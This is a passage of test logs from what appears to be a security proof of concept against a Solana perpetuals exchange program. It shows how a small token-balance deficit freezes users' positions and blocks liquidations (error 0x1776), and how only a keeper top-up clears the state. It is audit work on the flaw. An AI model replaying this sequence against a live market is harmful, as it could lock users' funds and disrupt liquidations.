  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150000077110, balance=150000075611
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T17:59:55.238869Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5: donated 1,000,000 USDH directly to market vault sig=kwSTdArQdPmZnMmkvL9zd58YCSUuLCNxf9igZNE4WxfhMT6gPf1aE9m3q7PeD2k9AUsE1WNexjDKbPWL32yi2nm donation_amount=1000000
2026-12-09T17:59:55.241736Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5 STATE after direct SPL donation s_after_donation=ShortSideSnapshot { primary_short: 150000046956, swap_impact_short: 0, claimable_fee_short: 25154, expected_min_short: 150000072110, collateral_sum_short: 999995000, counter_short: 151000065610, vault_balance: 151001065610 }
2026-12-09T17:59:57.277975Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5 STILL FROZEN: SPL donation did not clear InvalidTokenBalance error=RPC_SIMULATION_FAILED (exact program logs below)
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150001079360, balance=150001077861
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T18:00:00.830010Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5a OI-CAP/REDUCE-ONLY CONFIRMED: sacrificial Short blocked; 100% of USER_1's $1,000 position remains frozen error=RPC_SIMULATION_FAILED (exact program logs below)
2026-12-09T18:00:06.420712Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5b MASKED: sacrificial $1.05 Short unblocked $1,000 Long, but deficit remains committed pos_dummy=9QvKPMceftg7XN8H5bokJT8DrxzxMgWyF3XHNWPHS6j9 returned_to_user_b=998987729
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150001090170, balance=150001088671
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
2026-12-09T18:00:08.966282Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 5b BOUNDED FREEZE CONFIRMED: sacrificial $1.05 Short cannot exit (0x1776); >= $1.00 min_collateral remains stuck error=RPC_SIMULATION_FAILED (exact program logs below)
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150001090170, balance=150001088671
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T18:00:09.981357Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 6: MARKET_KEEPER executed market_transfer_in for exact deficit sig=5BDFjAf9YtMAxwPYhyiFvcZThYMRjSGqLnb6twqkSD4ay59cfdQCTGNCB9gHY1Jho5s1tTMUjgzCWtMbxbRdwrws topup_amount=1500
2026-12-09T18:00:12.526835Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 6 RECOVERED: sacrificial Short exited ONLY after keeper market_transfer_in returned_to_user_b=998987729 returned_from_dummy=1039210 s_final=ShortSideSnapshot { primary_short: 150001059466, swap_impact_short: 0, claimable_fee_short: 30704, expected_min_short: 150001090170, collateral_sum_short: 0, counter_short: 150001090171, vault_balance: 150002090171 }
ok
test anchor_test::poc_c06da2::c06da2_sole_position_liquidation_reverts_invalid_token_balance ... 2026-12-09T18:00:14.051974Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ STEP 0: zero-slack short-side state with col_other == 0 s0=ShortSideSnapshot { primary_short: 150001059466, swap_impact_short: 0, claimable_fee_short: 30704, expected_min_short: 150001090170, collateral_sum_short: 0, counter_short: 150001090171, vault_balance: 150002090171 }
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T18:00:17.604529Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ STEP 1: opened sole Long position ($1.08235 col, $10.50 size) pos_a=8DRJpdRhwPjczAS7tqMN2nmFdyApyTqW3EzeARQ1p2Ze collateral=1077100 size_in_usd=1050000000000000000000 size_in_tokens=6999
2026-12-09T18:00:17.604604Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ STEP 2: exact round $1,350.00 (-10.00%) then successive $1,340.00 update feth_entry_price_1e18=1500000000000000000000 feth_liq_price_1e18=1350000000000000000000 feth_next_price_1e18=1340000000000000000000
2026-12-09T18:00:19.649149Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ CONFIRMED ($1,350): PositionCut(Liquidate) reverted with InvalidTokenBalance (0x1776) error=RPC_SIMULATION_FAILED (exact program logs below)
  Program log: Instruction: Liquidate
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150002173020, balance=150002172521
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
2026-12-09T18:00:22.189749Z  INFO c06da2_sole_liq: anchor::anchor_test::poc_c06da2: SOLE-LIQ STEP 3 ($1,340): liquidation succeeded once price exited window (confirming window-scoped vs. committed persistence)
ok
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T18:00:22.700730Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: STATE label="before donation" internal_counter=100000000 vault_balance=100000000
2026-12-09T18:00:23.205365Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: donated tokens directly into the market vault sig=4Eo5c52BPaYMk9J43LzXtVTfVdrfKqrKCJi9hN9uSBWFguZNa8T66b9iYAWYLJZS3bxWKz65WunKaG1r5gGY2wKj amount=1000000
2026-12-09T18:00:23.207700Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: STATE label="after SPL donation" internal_counter=100000000 vault_balance=101000000
2026-12-09T18:00:23.712681Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: keeper executed market_transfer_in sig=3b19eCHqY4yzeKpybHyPMW5TrGLX1NP86GQRrnvDef3esKXZaiNojTbfudys8uQcwqHQ7mqngxSs5m96WTxX5qG1 amount=1000000
2026-12-09T18:00:23.715636Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: STATE label="after keeper market_transfer_in" internal_counter=101000000 vault_balance=102000000
2026-12-09T18:00:23.715693Z  INFO c06da2_donation: anchor::anchor_test::poc_c06da2: c06da2 donation test confirmed: 1000000 SPL donation left internal counter at 100000000 (vault=101000000); only keeper market_transfer_in moved counter to 101000000.
ok
test result: ok. 4 passed; 0 failed; 0 ignored; 0 measured; 103 filtered out; finished in 112.17s
```
